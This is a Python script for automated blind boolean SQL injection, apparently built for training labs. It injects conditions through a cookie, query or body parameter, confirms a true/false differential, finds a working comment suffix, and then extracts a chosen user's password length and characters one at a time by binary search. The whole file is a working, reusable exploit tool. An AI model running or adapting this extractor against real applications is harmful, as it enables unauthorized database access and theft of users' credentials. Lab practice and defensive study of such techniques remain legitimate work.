#!/usr/bin/env python3
"""
Generic blind boolean SQLi extractor.

Usage:
    python blind_sqli.py <lab_config.py>

The engine never changes between labs. All lab-specific values live in
the config file passed on the command line.
Have Burp running and set to intercept requests to the lab target. The script
will send requests through Burp and you can watch the injection in action.

RUNNING THE SCRIPT: python blind_sqli.py lab_config.py
"""

import argparse
import importlib.util
import re
import sys
import time

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ---------------------------------------------------------------------
# Config loading
# ---------------------------------------------------------------------
def load_config(path):
    spec = importlib.util.spec_from_file_location("lab_config", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    if not hasattr(mod, "CONFIG"):
        sys.exit(f"[!] {path} has no CONFIG dict")
    return mod.CONFIG


# ---------------------------------------------------------------------
# Engine
# ---------------------------------------------------------------------
class BlindSQLi:
    def __init__(self, cfg):
        self.cfg = cfg
        self.s = requests.Session()
        self.s.proxies = cfg.get("proxies",
                                 {"http": "http://127.0.0.1:8080",
                                  "https": "http://127.0.0.1:8080"})
        self.s.verify = cfg.get("verify_ssl", False)

    # ---- HTTP --------------------------------------------------------
    def _send(self, injected):
        c = self.cfg
        cookies = dict(c.get("extra_cookies", {}))
        params = None
        data = None

        where = c.get("inject_in", "cookie")
        name = c.get("inject_name", "TrackingId")
        if where == "cookie":
            cookies[name] = injected
        elif where == "query":
            params = {name: injected}
        elif where == "body":
            data = {name: injected}
        else:
            raise ValueError(f"bad inject_in: {where}")

        retries = c.get("retries", 3)
        delay = c.get("delay", 0.05)
        for attempt in range(retries):
            try:
                r = self.s.request(
                    c.get("method", "GET"), c["url"],
                    cookies=cookies, params=params, data=data,
                    timeout=c.get("timeout", 15),
                )
                time.sleep(delay)
                return r
            except requests.exceptions.RequestException as e:
                if attempt < retries - 1:
                    time.sleep(1.0)
                    continue
                print(f"[!] request error: {e}", file=sys.stderr)
                return None

    # ---- Success detection -------------------------------------------
    def _is_true(self, r):
        if r is None:
            return False
        c = self.cfg

        mode = c.get("marker_mode", "text")
        if mode == "time":
            return r.elapsed.total_seconds() >= c.get("time_threshold", 4.0)

        # text mode
        if c.get("marker_regex"):
            return bool(re.search(c["marker_regex"], r.text))
        if c.get("marker") is not None:
            return c["marker"] in r.text

        # marker not set yet -> auto-detect
        self._autodetect_marker()
        return self._is_true(r)

    def _autodetect_marker(self):
        print("[*] Auto-detecting success marker...")
        t = self._send(self._payload("'1'='1"))
        f = self._send(self._payload("'1'='2"))
        if t is None or f is None:
            sys.exit("[!] no response during marker detection")
        f_body = f.text
        for line in t.text.splitlines():
            s = line.strip()
            if s and s not in f_body:
                self.cfg["marker"] = s
                print(f"    marker = {s!r}")
                return
        sys.exit("[!] could not auto-detect a differential marker")

    # ---- Payload wrapping --------------------------------------------
    def _payload(self, condition_sql):
        c = self.cfg
        suf = c["suffix"] if c.get("use_suffix", True) else ""
        return f"{c.get('base_value', '')}{c.get('prefix', chr(39))} AND {condition_sql}{suf}"

    # ---- Phase 1: confirm injection ----------------------------------
    def confirm(self):
        print("[1] Confirming injection...")
        t = self._send(self._payload("'1'='1"))
        f = self._send(self._payload("'1'='2"))
        if self._is_true(t) and not self._is_true(f):
            print("    [OK] differential confirmed")
            return
        sys.exit(f"[!] no differential (true={self._is_true(t)}, false={self._is_true(f)})")

    # ---- Phase 2: detect working comment style -----------------------
    def detect_form(self):
        print("[2] Detecting working injection form...")
        for suffix, use in [("--", True), ("-- ", True), ("#", True), ("", False)]:
            old_suf, old_use = self.cfg.get("suffix"), self.cfg.get("use_suffix")
            self.cfg["suffix"], self.cfg["use_suffix"] = suffix, use

            sub_true = self._sub(f"SELECT '1' FROM {self.cfg['table']} "
                                 f"WHERE username='{self.cfg['username']}'")
            sub_false = self._sub(f"SELECT '2' FROM {self.cfg['table']} "
                                  f"WHERE username='{self.cfg['username']}'")

            t = self._send(self._payload(f"{sub_true}='1'"))
            f = self._send(self._payload(f"{sub_false}='1'"))
            ok = self._is_true(t) and not self._is_true(f)
            print(f"    suffix={suffix!r:<6} true={self._is_true(t)!s:<5} "
                  f"false={self._is_true(f)!s:<5} -> {'OK' if ok else 'no'}")
            if ok:
                return
            self.cfg["suffix"], self.cfg["use_suffix"] = old_suf, old_use
        sys.exit("[!] no working injection form found")

    @staticmethod
    def _sub(sql):
        return f"({sql})"

    # ---- Phase 3: length ---------------------------------------------
    def find_length(self):
        print("[*] Detecting password length...")
        c = self.cfg
        probe = self._payload(
            f"(SELECT '1' FROM {c['table']} WHERE username='{c['username']}' "
            f"AND LENGTH({c['password_col']})>0)='1'"
        )
        if not self._is_true(self._send(probe)):
            sys.exit("[!] LENGTH probe failed — check table/username/column")

        lo, hi = 1, c.get("length_upper", 100)
        while lo < hi:
            mid = (lo + hi) // 2
            cond = (f"(SELECT '1' FROM {c['table']} "
                    f"WHERE username='{c['username']}' "
                    f"AND LENGTH({c['password_col']})>{mid})='1'")
            if self._is_true(self._send(self._payload(cond))):
                lo = mid + 1
            else:
                hi = mid
        print(f"    length = {lo}")
        return lo

    # ---- Phase 4: characters -----------------------------------------
    def find_char(self, pos):
        c = self.cfg
        charset = c.get("charset", list(range(32, 127)))

        def cond_gt(m):
            return (f"(SELECT ASCII(SUBSTRING({c['password_col']},{pos},1)) "
                    f"FROM {c['table']} "
                    f"WHERE username='{c['username']}')>{m}")

        def cond_eq(v):
            return (f"(SELECT ASCII(SUBSTRING({c['password_col']},{pos},1)) "
                    f"FROM {c['table']} "
                    f"WHERE username='{c['username']}')={v}")

        if c.get("binary_search", True):
            lo, hi = charset[0], charset[-1]
            while lo < hi:
                mid = (lo + hi) // 2
                if self._is_true(self._send(self._payload(cond_gt(mid)))):
                    lo = mid + 1
                else:
                    hi = mid
            return chr(lo)

        for code in charset:
            if self._is_true(self._send(self._payload(cond_eq(code)))):
                return chr(code)
        return None

    def extract_password(self):
        c = self.cfg
        length = c.get("password_len") or self.find_length()
        print(f"[3] Extracting {length}-character password...")
        pw = ""
        for pos in range(1, length + 1):
            ch = self.find_char(pos)
            if ch is None:
                pw += "?"
                print(f"\n    [!] pos {pos}: no match")
            else:
                pw += ch
                sys.stdout.write(f"\r    {pw}")
                sys.stdout.flush()
        print()
        return pw

    # ---- Orchestration -----------------------------------------------
    def run(self):
        self.detect_form()
        pw = self.extract_password()
        print(f"\n[+] {self.cfg.get('username','administrator')} password: {pw}")
        return pw


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("config", help="path to a lab config .py")
    args = ap.parse_args()
    cfg = load_config(args.config)
    BlindSQLi(cfg).run()


if __name__ == "__main__":
    main()
